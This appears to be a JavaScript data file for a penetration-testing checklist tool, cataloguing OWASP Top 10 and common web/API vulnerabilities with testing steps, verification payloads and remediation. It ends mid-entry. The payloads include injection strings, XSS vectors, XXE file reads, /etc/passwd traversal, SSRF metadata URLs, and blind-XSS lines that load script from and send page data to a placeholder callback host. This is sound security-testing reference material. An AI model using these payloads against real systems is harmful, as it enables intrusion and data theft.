// Comprehensive Web & API Vulnerabilities Reference Tree
// Includes OWASP Top 10 (2021) + major web/API vulnerability classes.
// Each node includes: basic summary, step-by-step howTo, safe verification payloads, remediation, and references.

window.VAPT_VULNERABILITIES = {
  id: "vulnerabilities",
  label: "Vulnerabilities",
  subtitle: "OWASP Top 10 & Common Web/API Vulnerabilities — Details, How-To & Payloads",
  meta: {
    summary:
      "Reference library and checklist of OWASP Top 10 (2021) and common web/API vulnerabilities. Right-click any vulnerability node (or hover and click info) to read its overview, step-by-step testing methodology, safe verification payloads, and remediation guidance. Mark each node Testing (yellow), Tested (green), or Vulnerability found (red) as you assess your authorized target.",
    references: [
      {
        label: "OWASP Top 10 (2021)",
        url: "https://owasp.org/Top10/"
      },
      {
        label: "PortSwigger Web Security Academy — All Topics",
        url: "https://portswigger.net/web-security/all-topics"
      }
    ]
  },
  children: [
    {
      id: "vuln-owasp-top10",
      label: "OWASP Top 10 (2021)",
      meta: {
        summary:
          "Standard awareness checklist representing the 10 most critical web application security risks defined by OWASP."
      },
      children: [
        {
          id: "owasp-a01",
          label: "A01: Broken Access Control",
          meta: {
            summary:
              "Users can act outside their intended permissions — accessing other users' data, performing privileged actions, or bypassing authorization checks.",
            howTo: [
              "Map every action per role (unauthenticated, low-privilege user, admin).",
              "Replay requests from a higher-privileged session using a lower-privileged or unauthenticated session.",
              "Modify object identifiers, role flags, and HTTP methods to test server-side enforcement.",
              "Test direct access to restricted routes and static/uploaded file URLs."
            ],
            codeTitle: "Checks & Payloads",
            code: [
              "# Change HTTP method on restricted actions",
              "GET / PATCH / PUT / DELETE / HEAD / OPTIONS",
              "",
              "# Try header-based access bypass checks (authorized testing only)",
              "X-Original-URL: <restricted-path>",
              "X-Rewrite-URL: <restricted-path>",
              "X-Forwarded-For: 127.0.0.1",
              "",
              "# Swap object IDs / UUIDs between two authorized test accounts"
            ].join("\n"),
            remediation:
              "Deny by default. Enforce server-side authorization and object-ownership checks on every request using a centralized access-control layer."
          }
        },
        {
          id: "owasp-a02",
          label: "A02: Cryptographic Failures",
          meta: {
            summary:
              "Sensitive data is exposed due to missing/weak encryption in transit or at rest, weak hashing algorithms, or hardcoded keys.",
            howTo: [
              "Check if HTTP redirects cleanly to HTTPS and HSTS header is present.",
              "Inspect TLS versions and cipher suites (e.g., look for TLS 1.0/1.1 or weak ciphers).",
              "Look for sensitive values in URL query strings, localStorage, cookies, or JS bundles.",
              "Check password reset tokens, session IDs, and hashes for predictable or weak formats (MD5/SHA1/Base64)."
            ],
            codeTitle: "Headers & Indicators to Check",
            code: [
              "Strict-Transport-Security: max-age=31536000; includeSubDomains",
              "",
              "# Common weak algorithms / encodings to flag if storing secrets:",
              "MD5 (32 hex chars), SHA-1 (40 hex chars), unsalted SHA-256, plaintext, reversible Base64"
            ].join("\n"),
            remediation:
              "Enforce TLS 1.2+/1.3 with HSTS, use Argon2id/bcrypt/scrypt for passwords, AES-GCM for data at rest, and never expose secrets in client-side code or URLs."
          }
        },
        {
          id: "owasp-a03",
          label: "A03: Injection",
          meta: {
            summary:
              "Untrusted input is interpreted as code or commands by an interpreter (SQL, NoSQL, OS shell, LDAP, template engine, or XML parser).",
            howTo: [
              "Identify every user-controlled input (query, body, headers, cookies, filenames).",
              "Insert syntax-breaking characters one parameter at a time and observe error messages or timing/content diffs.",
              "Confirm with benign boolean or delay payloads rather than destructive queries.",
              "See the dedicated Injection category for specific payload sets."
            ],
            codeTitle: "Quick Syntax Probes",
            code: [
              "' \" ` ; | & $() {{7*7}} ${7*7} <foo/>",
              "' OR '1'='1'--",
              "' AND 1=1--  vs  ' AND 1=2--"
            ].join("\n"),
            remediation:
              "Use parameterized queries / prepared statements, safe APIs instead of shell execution, strict allowlist validation, and context-aware encoding."
          }
        },
        {
          id: "owasp-a04",
          label: "A04: Insecure Design",
          meta: {
            summary:
              "Flaws in architecture or business logic that cannot be fixed by simple coding patches alone (missing rate limits, broken multi-step workflows, insecure trust assumptions).",
            howTo: [
              "Trace multi-step workflows and test skipping or reordering steps.",
              "Test negative quantities, zero values, extreme lengths, and race conditions.",
              "Verify server-side recalculation of totals, limits, and entitlements.",
              "Check for missing anti-automation / throttling on sensitive flows."
            ],
            codeTitle: "Logic Edge-Case Values",
            code: [
              "0, -1, -999, 0.0001, 999999999",
              "null, \"\", [], {}, true, false",
              "Duplicate concurrent requests (race window)"
            ].join("\n"),
            remediation:
              "Perform threat modeling during design, enforce invariants on the server, bind workflow steps with server-side state, and add abuse-case rate limits."
          }
        },
        {
          id: "owasp-a05",
          label: "A05: Security Misconfiguration",
          meta: {
            summary:
              "Insecure default settings, verbose stack traces, open cloud buckets, unnecessary HTTP methods, or missing security headers.",
            howTo: [
              "Review HTTP response headers (CSP, HSTS, X-Frame-Options, X-Content-Type-Options, Referrer-Policy).",
              "Trigger malformed requests or missing routes to check for verbose stack traces or framework debug pages.",
              "Check for directory listings, default credentials, exposed admin/metrics endpoints, or permissive CORS."
            ],
            codeTitle: "Checks",
            code: [
              "OPTIONS * / TRACE method check",
              "Missing headers: CSP, HSTS, X-Frame-Options, X-Content-Type-Options",
              "Debug files / env leaks / backup extensions (.bak, .old, .zip, .swp)"
            ].join("\n"),
            remediation:
              "Harden configurations via repeatable baselines, disable debug modes in production, strip version banners, and apply strict security headers."
          }
        },
        {
          id: "owasp-a06",
          label: "A06: Vulnerable & Outdated Components",
          meta: {
            summary:
              "Using libraries, frameworks, plugins, or server software with known CVEs or end-of-life status.",
            howTo: [
              "Identify exact versions via response headers, JS library comments, generator meta tags, and Wappalyzer.",
              "Cross-check detected versions against NVD, GitHub Advisories, or vendor release notes.",
              "Only verify CVE impact safely on authorized targets without destructive exploits."
            ],
            codeTitle: "Version Discovery Sources",
            code: [
              "Server / X-Powered-By / X-AspNet-Version headers",
              "Client JS libraries (e.g., jQuery, Lodash, Bootstrap, Angular versions)",
              "HTML <meta name=\"generator\"> and source map files (.js.map)"
            ].join("\n"),
            remediation:
              "Maintain an SBOM, automate dependency scanning (SCA), remove unused packages, and patch libraries promptly."
          }
        },
        {
          id: "owasp-a07",
          label: "A07: Identification & Authentication Failures",
          meta: {
            summary:
              "Weaknesses allowing attackers to bypass login, hijack sessions, brute-force credentials, or take over accounts.",
            howTo: [
              "Test login for rate limiting, lockout, MFA enforcement, and account enumeration differences.",
              "Inspect session token entropy, cookie flags, and invalidation on logout / password change.",
              "Verify password reset token randomness, expiration, single-use, and host-header safety."
            ],
            codeTitle: "Auth Checks",
            code: [
              "Password reuse / weak password acceptance",
              "Login response timing & message diff (valid vs invalid user)",
              "Old session cookie reuse after logout or password reset",
              "MFA step skipping (direct request to post-MFA route)"
            ].join("\n"),
            remediation:
              "Enforce MFA, strong password policies, strict rate limiting, secure session rotation/invalidation, and short-lived single-use reset tokens."
          }
        },
        {
          id: "owasp-a08",
          label: "A08: Software & Data Integrity Failures",
          meta: {
            summary:
              "Trusting unverified code, plugins, CDN assets, serialized objects, or CI/CD artifacts without integrity checks.",
            howTo: [
              "Check external <script>/<link> tags for Subresource Integrity (SRI) attributes.",
              "Inspect cookies, hidden fields, and API payloads for serialized objects (Java, PHP, Python pickle, .NET).",
              "Review client-side signed/unsigned state tokens (e.g., JWT algorithm tampering)."
            ],
            codeTitle: "Serialized Object Signatures",
            code: [
              "# Java serialized (Base64): rO0AB...",
              "# PHP serialized: O:4:\"User\":1:{...} / a:2:{...}",
              "# .NET ViewState / BinaryFormatter indicators",
              "# External scripts missing integrity=\"sha384-...\""
            ].join("\n"),
            remediation:
              "Verify cryptographic signatures before processing updates/tokens, use SRI on third-party assets, and avoid unsafe deserialization of untrusted data."
          }
        },
        {
          id: "owasp-a09",
          label: "A09: Security Logging & Monitoring Failures",
          meta: {
            summary:
              "Insufficient logging, alerting, or tamper protection prevents detecting and investigating attacks.",
            howTo: [
              "Note whether repeated failed logins or authorization failures trigger alerts, throttling, or captchas (coordinate with engagement contacts).",
              "Check if sensitive actions (password/email/role change) send user notifications.",
              "Check for log injection (CRLF) where logs are viewable in the application."
            ],
            codeTitle: "Safe Checks",
            code: [
              "Confirm email/audit notification on sensitive account changes",
              "CRLF test string (only in authorized non-destructive test env): test%0d%0aINFO:test"
            ].join("\n"),
            remediation:
              "Log auth, access-control, and high-value events with structured timestamps and correlation IDs; sanitize user input in logs; centralize alerting."
          }
        },
        {
          id: "owasp-a10",
          label: "A10: Server-Side Request Forgery (SSRF)",
          meta: {
            summary:
              "The server fetches a user-supplied URL, allowing attackers to reach internal services, localhost, or cloud metadata endpoints.",
            howTo: [
              "Find features that fetch URLs, webhooks, avatars, PDF generators, XML imports, or link previews.",
              "Test with an out-of-band callback domain you control (e.g., Burp Collaborator / interactsh).",
              "Test safe internal/loopback resolution differences and bypasses if URL filtering exists."
            ],
            codeTitle: "Verification Payloads",
            code: [
              "http://<your-collaborator-domain>/",
              "http://127.0.0.1:<port>/",
              "http://localhost/",
              "http://[::1]/",
              "http://2130706433/            # decimal 127.0.0.1",
              "http://169.254.169.254/latest/meta-data/  # AWS IMDSv1 check (only if authorized)",
              "http://metadata.google.internal/          # GCP check (only if authorized)"
            ].join("\n"),
            remediation:
              "Use strict domain/IP allowlists after DNS resolution, block private/link-local ranges, disable redirects to internal hosts, and require IMDSv2."
          }
        }
      ]
    },
    {
      id: "vuln-injection",
      label: "Injection",
      meta: {
        summary: "Flaws where untrusted input alters queries, commands, or templates processed by a backend interpreter."
      },
      children: [
        {
          id: "v-sqli",
          label: "SQL Injection (SQLi)",
          meta: {
            summary:
              "User input is concatenated into SQL queries, enabling authentication bypass, unauthorized data reads, or database tampering (Error-based, Union-based, Boolean-blind, Time-blind).",
            howTo: [
              "Send single quote ('), double quote (\"), and backslash (\\) to trigger syntax errors or response changes.",
              "Compare true vs false boolean conditions to detect blind SQLi.",
              "Use benign time-delay probes to detect silent blind SQLi.",
              "Confirm column count with ORDER BY only on confirmed injectable inputs in authorized environments."
            ],
            codeTitle: "Safe Verification Payloads",
            code: [
              "# Error / syntax probes",
              "'",
              "\"",
              "'--",
              "\\ ",
              "",
              "# Boolean-blind checks (compare responses)",
              "' AND 1=1-- -",
              "' AND 1=2-- -",
              "1 OR 1=1",
              "' OR '1'='1'-- -",
              "",
              "# Time-blind checks (benign 3-5s delay)",
              "' AND SLEEP(5)-- -              # MySQL",
              "'; SELECT pg_sleep(5)--         # PostgreSQL",
              "'; WAITFOR DELAY '0:0:5'--      # MSSQL",
              "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)-- # Oracle",
              "",
              "# Auth bypass check (test account only)",
              "admin'-- -"
            ].join("\n"),
            remediation:
              "Use parameterized queries / prepared statements everywhere, enforce least-privilege DB accounts, and suppress raw database errors.",
            references: [
              { label: "PortSwigger — SQL Injection", url: "https://portswigger.net/web-security/sql-injection" }
            ]
          }
        },
        {
          id: "v-nosqli",
          label: "NoSQL Injection",
          meta: {
            summary:
              "Untrusted JSON objects or query operators (e.g., MongoDB $ne, $gt, $regex) alter NoSQL queries to bypass auth or extract data.",
            howTo: [
              "Test form and JSON fields by sending operator objects instead of plain strings.",
              "Check URL-encoded bracket notation in query/form parameters.",
              "Compare response for always-true operator vs always-false operator."
            ],
            codeTitle: "Payloads (MongoDB-style)",
            code: [
              "# JSON body",
              "{\"username\": {\"$ne\": null}, \"password\": {\"$ne\": null}}",
              "{\"username\": {\"$regex\": \"^a\"}, \"password\": {\"$ne\": \"\"}}",
              "{\"$where\": \"1==1\"}",
              "",
              "# Form / query string",
              "username[$ne]=invalid&password[$ne]=invalid",
              "username[$gt]=",
              "",
              "# Syntax probe",
              "'\"\\;$"
            ].join("\n"),
            remediation:
              "Validate strict scalar types (reject objects/arrays where strings are expected), avoid $where/JS evaluation, and sanitize query keys."
          }
        },
        {
          id: "v-cmdi",
          label: "OS Command Injection",
          meta: {
            summary:
              "User input is passed into a system shell command, allowing arbitrary OS command execution.",
            howTo: [
              "Look for features invoking ping, DNS lookup, file conversion, image resizing, PDF export, or backups.",
              "Inject shell command separators with benign output or timing commands (whoami, id, echo, sleep).",
              "For blind cases, use out-of-band DNS callbacks (Collaborator / interactsh)."
            ],
            codeTitle: "Benign Verification Payloads",
            code: [
              "# Output-based (Linux/macOS)",
              "; id",
              "| whoami",
              "&& echo VAPT_TEST",
              "$(echo VAPT_TEST)",
              "`echo VAPT_TEST`",
              "",
              "# Output-based (Windows)",
              "& whoami",
              "| echo VAPT_TEST",
              "",
              "# Blind timing-based",
              "; sleep 5",
              "| sleep 5",
              "& ping -n 5 127.0.0.1 &",
              "",
              "# Blind out-of-band DNS",
              "; nslookup <your-collaborator-domain>"
            ].join("\n"),
            remediation:
              "Avoid invoking shell interpreters; use parameterized OS APIs with argument arrays and strict allowlist validation."
          }
        },
        {
          id: "v-ssti",
          label: "Server-Side Template Injection (SSTI)",
          meta: {
            summary:
              "User input is embedded directly into a server-side template (Jinja2, Twig, Freemarker, Handlebars, ERB, Velocity), allowing expression evaluation or RCE.",
            howTo: [
              "Identify inputs reflected in emails, PDFs, profile previews, custom themes, or error messages.",
              "Submit harmless mathematical expressions in multiple template syntaxes.",
              "If 49 is returned instead of literal {{7*7}}, fingerprint the exact template engine safely."
            ],
            codeTitle: "Detection Payloads",
            code: [
              "{{7*7}}          # Jinja2 / Twig -> 49",
              "${7*7}           # Freemarker / Velocity / EL -> 49",
              "<%= 7*7 %>       # ERB (Ruby) -> 49",
              "#{7*7}           # Ruby / Pug / Java EL -> 49",
              "*{7*7}           # Spring Thymeleaf -> 49",
              "{{7*'7'}}       # Jinja2 -> 7777777 | Twig -> 49",
              "${{<%[%'\"}}%\\   # Polyglot error probe"
            ].join("\n"),
            remediation:
              "Never render raw user input as a template; pass untrusted values only as data context variables and enable sandboxing/logic-less templates."
          }
        },
        {
          id: "v-xxe",
          label: "XML External Entity (XXE)",
          meta: {
            summary:
              "Insecure XML parsers process external DTD entities, enabling local file read, SSRF, or denial of service.",
            howTo: [
              "Identify endpoints accepting XML (SOAP, SVG uploads, DOCX/XLSX, SAML, RSS, or JSON endpoints that accept Content-Type: application/xml).",
              "Send a harmless internal entity definition first to check parser evaluation.",
              "For blind XXE, point an external entity at a collaborator/callback URL."
            ],
            codeTitle: "Safe Verification Payloads",
            code: [
              "# Harmless entity reflection test",
              "<!DOCTYPE foo [ <!ENTITY test \"XXE_CONFIRMED\"> ]>",
              "<data>&test;</data>",
              "",
              "# Local file read check (Linux)",
              "<!DOCTYPE foo [ <!ENTITY xxe SYSTEM \"file:///etc/hostname\"> ]>",
              "<data>&xxe;</data>",
              "",
              "# Out-of-band blind XXE",
              "<!DOCTYPE foo [ <!ENTITY xxe SYSTEM \"http://<your-collaborator-domain>/\"> ]>",
              "<data>&xxe;</data>",
              "",
              "# SVG upload XXE probe",
              "<svg xmlns=\"http://www.w3.org/2000/svg\"></svg>  # test with DOCTYPE entity"
            ].join("\n"),
            remediation:
              "Disable DTDs and external entity resolution in the XML parser configuration (e.g., disallow-doctype-decl, defusedxml)."
          }
        },
        {
          id: "v-ldap",
          label: "LDAP Injection",
          meta: {
            summary:
              "Unsanitized input modifies LDAP directory search filters, enabling auth bypass or directory enumeration.",
            howTo: [
              "Test login or directory search forms backed by Active Directory / LDAP.",
              "Insert wildcard (*) or filter-breaking parentheses and observe response differences."
            ],
            codeTitle: "Verification Payloads",
            code: [
              "*",
              "*)(&",
              "*)(uid=*))(|(uid=*",
              "admin)(&)",
              "\\2a"
            ].join("\n"),
            remediation:
              "Escape LDAP special characters per RFC 4515 and use parameterized directory APIs."
          }
        },
        {
          id: "v-xpath",
          label: "XPath Injection",
          meta: {
            summary:
              "User input is concatenated into XPath queries against XML documents, allowing bypass or data extraction.",
            howTo: [
              "Probe XML-backed search/login fields with quote and boolean expressions."
            ],
            codeTitle: "Verification Payloads",
            code: [
              "' or '1'='1",
              "' or 1=1 or ''='",
              "//* | //*"
            ].join("\n"),
            remediation:
              "Use parameterized XPath queries or precompiled expressions with variable bindings."
          }
        },
        {
          id: "v-crlf",
          label: "CRLF / HTTP Response Splitting",
          meta: {
            summary:
              "Injected CR (%0d) and LF (%0a) characters break HTTP headers or log lines, enabling header injection, cookie setting, or XSS.",
            howTo: [
              "Test parameters reflected in Location, Set-Cookie, or custom response headers.",
              "Check if encoded CRLF sequences produce a new header line in the raw HTTP response."
            ],
            codeTitle: "Payloads",
            code: [
              "%0d%0aX-Injected-Header:true",
              "%0d%0aSet-Cookie:vapt=1",
              "\\r\\nX-Injected-Header:true",
              "%E5%98%8A%E5%98%8DX-Injected:true  # Unicode CR/LF bypass"
            ].join("\n"),
            remediation:
              "Strip or reject CR/LF characters before placing user input into HTTP headers or logs."
          }
        },
        {
          id: "v-csv",
          label: "CSV / Formula Injection",
          meta: {
            summary:
              "User-controlled text exported to CSV/XLSX begins with formula triggers (=, +, -, @), executing formulas when opened in spreadsheet software.",
            howTo: [
              "Save a harmless formula string in a profile/name/comment field that appears in a CSV/Excel export.",
              "Inspect the raw exported CSV file to check whether the leading character is escaped."
            ],
            codeTitle: "Benign Verification Payloads",
            code: [
              "=1+1",
              "=HYPERLINK(\"http://<your-collaborator-domain>\",\"click\")",
              "+1+1",
              "-1+1",
              "@SUM(1+1)"
            ].join("\n"),
            remediation:
              "Prefix cells starting with =, +, -, @, tab, or CR with a single quote (') or sanitize during export."
          }
        }
      ]
    },
    {
      id: "vuln-xss",
      label: "Cross-Site Scripting (XSS)",
      meta: {
        summary:
          "Injection of attacker-controlled JavaScript into pages viewed by users, leading to session theft, account takeover, or unauthorized actions."
      },
      children: [
        {
          id: "v-xss-reflected",
          label: "Reflected XSS",
          meta: {
            summary:
              "Untrusted input from the current HTTP request (query, path, header) is reflected directly into the HTML/JS response without proper output encoding.",
            howTo: [
              "Send a unique canary string (e.g., vapt9876) and inspect exact reflection context in the raw response (HTML body, attribute, JS string, URL, CSS).",
              "Test which special characters survive unencoded: < > \" ' ` / ( ) ;",
              "Use a benign context-matching payload (e.g., alert(document.domain) or console.log) to confirm execution."
            ],
            codeTitle: "Context-Specific Benign Payloads",
            code: [
              "# HTML body context",
              "<script>alert(1)</script>",
              "<img src=x onerror=alert(1)>",
              "<svg/onload=alert(1)>",
              "",
              "# HTML attribute context",
              "\" autofocus onfocus=alert(1) x=\"",
              "' onmouseover=alert(1) '",
              "\"><svg/onload=alert(1)>",
              "",
              "# JavaScript string context",
              "';alert(1)//",
              "\";alert(1)//",
              "</script><script>alert(1)</script>",
              "",
              "# URL / href context",
              "javascript:alert(1)"
            ].join("\n"),
            remediation:
              "Apply strict context-aware output encoding, use safe DOM APIs (textContent), sanitize rich HTML with DOMPurify, and deploy a strong Content-Security-Policy (CSP)."
          }
        },
        {
          id: "v-xss-stored",
          label: "Stored (Persistent) XSS",
          meta: {
            summary:
              "Malicious script is saved on the server (profile, comment, ticket, filename, bio) and executed whenever any user or admin views the rendered page.",
            howTo: [
              "Test every persistent field across user and admin interfaces using unique canary tags.",
              "Check secondary rendering locations (admin dashboards, exports, email previews, notifications).",
              "Clean up all test payloads after validation in authorized environments."
            ],
            codeTitle: "Benign Stored Probes",
            code: [
              "vapt_canary_<b id=x></b>",
              "<img src=x onerror=alert(document.domain)>",
              "<svg onload=alert(1)>",
              "\"><img src=x onerror=alert(1)>"
            ].join("\n"),
            remediation:
              "Encode on output for every rendering context (including admin panels), sanitize allowed HTML server-side, and enforce CSP."
          }
        },
        {
          id: "v-xss-dom",
          label: "DOM-based XSS",
          meta: {
            summary:
              "Client-side JavaScript reads untrusted sources (location.hash, location.search, postMessage, document.referrer) and writes them into unsafe sinks (innerHTML, eval, document.write).",
            howTo: [
              "Inspect frontend JS for sources and sinks in DevTools.",
              "Test fragment identifiers (#...) that never hit the server.",
              "Confirm execution inside the browser without relying on server reflection."
            ],
            codeTitle: "Sources, Sinks & Probes",
            code: [
              "# Common sources: location.hash, location.search, window.name, document.referrer, postMessage",
              "# Common sinks: innerHTML, outerHTML, document.write, eval, setTimeout, jQuery .html()",
              "",
              "# Fragment probes",
              "#<img src=x onerror=alert(1)>",
              "#\"><svg/onload=alert(1)>",
              "?next=javascript:alert(1)"
            ].join("\n"),
            remediation:
              "Prefer textContent / setAttribute safely, avoid eval / innerHTML on untrusted data, adopt Trusted Types, and sanitize with DOMPurify."
          }
        },
        {
          id: "v-xss-blind",
          label: "Blind XSS",
          meta: {
            summary:
              "Stored payload executes in an out-of-view context such as an internal support desk, logging dashboard, or admin panel.",
            howTo: [
              "Submit authorized callback payloads into contact forms, User-Agent headers, tickets, and feedback fields (only with explicit scope approval).",
              "Wait for callback notification confirming execution origin."
            ],
            codeTitle: "Safe Concept Payload",
            code: [
              "\"><script src=//your-authorized-callback-host/x></script>",
              "<img src=x onerror=\"fetch('//your-authorized-callback-host/?loc='+encodeURIComponent(location.href))\">"
            ].join("\n"),
            remediation:
              "Encode untrusted data in all internal tools, admin consoles, and log viewers; apply strict CSP on back-office apps."
          }
        }
      ]
    },
    {
      id: "vuln-access",
      label: "Broken Access Control",
      meta: {
        summary: "Missing or flawed authorization checks allowing access to unauthorized objects, functions, files, or origins."
      },
      children: [
        {
          id: "v-idor",
          label: "IDOR / BOLA",
          meta: {
            summary:
              "Insecure Direct Object Reference / Broken Object Level Authorization — modifying an identifier accesses another user's object due to missing server-side ownership validation.",
            howTo: [
              "Use two authorized test accounts (User A and User B).",
              "Create a resource as User B and note its identifier (numeric ID, UUID, slug, filename).",
              "Replay the read/update/delete request using User A's session with User B's identifier.",
              "Also test unauthenticated access, HTTP method swaps, and parameter pollution."
            ],
            codeTitle: "Testing Variations",
            code: [
              "# Increment / swap numeric IDs or UUIDs between test accounts A & B",
              "# Try array / batch wrapping: {\"id\": [<userA_id>, <userB_id>]}",
              "# Try HTTP Parameter Pollution: id=<userA_id>&id=<userB_id>",
              "# Try alternate API versions (e.g., v1 vs v2)",
              "# Try adding file extensions (.json) or trailing slashes"
            ].join("\n"),
            remediation:
              "Verify server-side ownership/authorization for every object access on every HTTP method; do not rely on unguessable IDs alone."
          }
        },
        {
          id: "v-privesc",
          label: "Privilege Escalation (Horizontal & Vertical)",
          meta: {
            summary:
              "Horizontal: accessing another user's same-level account. Vertical: gaining admin/higher-role capabilities from a low-privileged user.",
            howTo: [
              "Replay privileged requests captured as an admin using a regular user's token.",
              "Test modifying role, permissions, tenantId, or isAdmin fields during registration or profile updates.",
              "Check forced browsing directly to discovered admin URLs."
            ],
            codeTitle: "Common Role Tampering Keys",
            code: [
              "\"role\": \"admin\"",
              "\"isAdmin\": true",
              "\"is_admin\": 1",
              "\"permissions\": [\"*\"]",
              "\"account_type\": \"enterprise\""
            ].join("\n"),
            remediation:
              "Use server-side allowlisted DTOs, verify role permissions on every protected handler, and never trust client-supplied role fields."
          }
        },
        {
          id: "v-lfi",
          label: "Path Traversal / LFI / RFI",
          meta: {
            summary:
              "Manipulating file-path inputs allows reading arbitrary server files (Path Traversal / Local File Inclusion) or including remote files (RFI).",
            howTo: [
              "Identify parameters referencing filenames, templates, downloads, locales, or images.",
              "Test ../ and encoded variants targeting harmless system files like /etc/hostname or /etc/passwd.",
              "Check double-encoding and null-byte/filter bypasses."
            ],
            codeTitle: "Verification Payloads",
            code: [
              "../../../../etc/passwd",
              "..\\..\\..\\..\\windows\\win.ini",
              "..%2f..%2f..%2f..%2fetc%2fpasswd",
              "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
              "....//....//....//etc/passwd",
              "..%252f..%252f..%252fetc%252fpasswd   # double URL-encoded",
              "/etc/passwd                            # absolute path check",
              "php://filter/convert.base64-encode/resource=index.php  # PHP LFI check"
            ].join("\n"),
            remediation:
              "Use indirect IDs mapped to server-side filenames, canonicalize paths and verify they stay inside the allowed base directory, and disable remote includes."
          }
        },
        {
          id: "v-cors",
          label: "CORS Misconfiguration",
          meta: {
            summary:
              "Overly permissive Access-Control-Allow-Origin headers combined with Access-Control-Allow-Credentials: true let malicious origins read authenticated responses.",
            howTo: [
              "Send requests with custom Origin headers and inspect reflected ACAO & ACAC response headers.",
              "Test arbitrary origin, null origin, prefix/suffix match bypasses, and HTTP subdomain trust."
            ],
            codeTitle: "Origin Header Probes",
            code: [
              "Origin: https://evil.example",
              "Origin: null",
              "Origin: https://<target>.evil.example",
              "Origin: https://evil<target>",
              "Origin: http://<target>      # protocol downgrade check"
            ].join("\n"),
            remediation:
              "Maintain an exact-match origin allowlist, never reflect arbitrary origins with credentials enabled, and avoid trusting null."
          }
        }
      ]
    },
    {
      id: "vuln-auth",
      label: "Authentication & Session",
      meta: {
        summary: "Weaknesses in login, registration, password recovery, session management, JWTs, OAuth, and MFA."
      },
      children: [
        {
          id: "v-jwt",
          label: "JWT Vulnerabilities",
          meta: {
            summary:
              "Weak signature verification, alg:none acceptance, weak HMAC secrets, RS256→HS256 confusion, or kid header injection allow forging tokens.",
            howTo: [
              "Decode header and payload (Base64URL) and inspect alg, kid, jku, iss, exp, and role claims.",
              "Test alg set to none with empty signature.",
              "Test modifying payload claims without re-signing (verifies signature checking).",
              "Check if expired tokens remain accepted and whether a weak secret exists (offline authorized check)."
            ],
            codeTitle: "Header / Tampering Checks",
            code: [
              "# alg: none test",
              "{\"alg\":\"none\",\"typ\":\"JWT\"}  (strip signature, keep trailing dot)",
              "{\"alg\":\"None\",\"typ\":\"JWT\"}",
              "",
              "# Remove signature while keeping payload intact",
              "# Modify role / sub / user_id claim & replay",
              "# kid path traversal probe: \"kid\": \"../../dev/null\" with empty key",
              "# Check token revocation on logout & password change"
            ].join("\n"),
            remediation:
              "Pin expected signing algorithms explicitly server-side, reject none, use strong CSPRNG keys (or asymmetric keys), validate exp/iss/aud, and revoke on logout."
          }
        },
        {
          id: "v-oauth",
          label: "OAuth 2.0 / SSO Misconfiguration",
          meta: {
            summary:
              "Missing state parameter (login CSRF), loose redirect_uri validation (code/token theft), PKCE omission, or account linking flaws.",
            howTo: [
              "Inspect the authorization redirect for state and code_challenge (PKCE).",
              "Test modifying redirect_uri to external domains, subdomains, path traversal, or open redirects.",
              "Test replaying authorization codes and removing the state parameter."
            ],
            codeTitle: "redirect_uri Probes",
            code: [
              "redirect_uri=https://evil.example/cb",
              "redirect_uri=https://<target>@evil.example/cb",
              "redirect_uri=https://<target>.evil.example/cb",
              "redirect_uri=https://<target>/valid/../open-redirect",
              "# Remove or tamper state parameter and complete flow"
            ].join("\n"),
            remediation:
              "Enforce exact redirect_uri matching, mandatory cryptographic state validation, PKCE, short-lived single-use codes, and verified email ownership for account linking."
          }
        },
        {
          id: "v-session",
          label: "Session Management Flaws",
          meta: {
            summary:
              "Predictable session IDs, missing Secure/HttpOnly/SameSite flags, session fixation, or failure to invalidate sessions on logout/password reset.",
            howTo: [
              "Inspect Set-Cookie attributes on login response.",
              "Compare session cookie value before and after login (should rotate).",
              "Replay old session cookie after logout and after password change."
            ],
            codeTitle: "Expected Cookie Flags",
            code: [
              "Set-Cookie: session=<CSPRNG>; Secure; HttpOnly; SameSite=Lax; Path=/",
              "",
              "# Failure indicators:",
              "- Missing HttpOnly (XSS cookie theft)",
              "- Missing Secure (sent over HTTP)",
              "- Same session ID pre-login and post-login (fixation)",
              "- Session still valid after logout"
            ].join("\n"),
            remediation:
              "Generate high-entropy session IDs, regenerate on login/privilege change, set Secure/HttpOnly/SameSite, enforce idle/absolute timeouts, and revoke server-side."
          }
        },
        {
          id: "v-pwreset",
          label: "Weak Password Reset / Account Takeover",
          meta: {
            summary:
              "Predictable/reusable reset tokens, Host Header poisoning in reset links, token leakage in Referer, or missing token binding to the target account.",
            howTo: [
              "Test requesting a reset link with a modified Host or X-Forwarded-Host header (authorized test account only).",
              "Verify token expires, cannot be reused, and invalidates after password change.",
              "Check if another user's email can be swapped in the reset-confirm POST request."
            ],
            codeTitle: "Checks",
            code: [
              "Host: evil.example",
              "X-Forwarded-Host: evil.example",
              "# Check token length/entropy (compare 2 tokens requested for test account)",
              "# Check if token is leaked in Referer header or response JSON body"
            ].join("\n"),
            remediation:
              "Generate CSPRNG single-use tokens with short expiry, construct reset links from a hardcoded trusted base URL, and bind tokens strictly to the user ID."
          }
        },
        {
          id: "v-mfa",
          label: "2FA / MFA Bypass",
          meta: {
            summary:
              "Skip MFA step via direct navigation, response tampering, brute-forcing 4–6 digit OTP codes, or reusing another user's valid OTP.",
            howTo: [
              "Complete step 1 (password) and try accessing authenticated pages directly before step 2.",
              "Inspect step 2 response JSON for boolean flags (e.g., success:false → true in client-side check).",
              "Check OTP rate limiting and expiration using your own test account."
            ],
            codeTitle: "Checks",
            code: [
              "Response tampering: {\"verified\": false} -> {\"verified\": true}",
              "Blank/null OTP code submission: {\"otp\": \"\"} / {\"otp\": null}",
              "OTP code reuse after successful login",
              "Missing rate limiting on OTP verification endpoint"
            ].join("\n"),
            remediation:
              "Enforce MFA state server-side before issuing full session credentials, rate-limit OTP attempts strictly, and expire codes quickly."
          }
        },
        {
          id: "v-bruteforce",
          label: "Brute Force & Account Enumeration",
          meta: {
            summary:
              "Missing throttling enables credential stuffing, and distinct messages/timings reveal valid usernames or emails.",
            howTo: [
              "Compare error messages, HTTP status codes, and response times between valid and invalid test accounts.",
              "Check login, registration, and password-reset endpoints for enumeration.",
              "Check rate limits safely without causing lockout disruption or DoS."
            ],
            codeTitle: "Indicators",
            code: [
              "\"User not found\" vs \"Incorrect password\"",
              "\"Email already registered\" on signup",
              "Noticeable response-time gap (e.g., bcrypt skipped for unknown user)",
              "Missing Retry-After / 429 / backoff after repeated invalid attempts"
            ].join("\n"),
            remediation:
              "Return generic messages with consistent timing, enforce per-account/IP rate limiting, and support MFA & bot protections."
          }
        }
      ]
    },
    {
      id: "vuln-client",
      label: "Request Forgery & Client-Side",
      meta: {
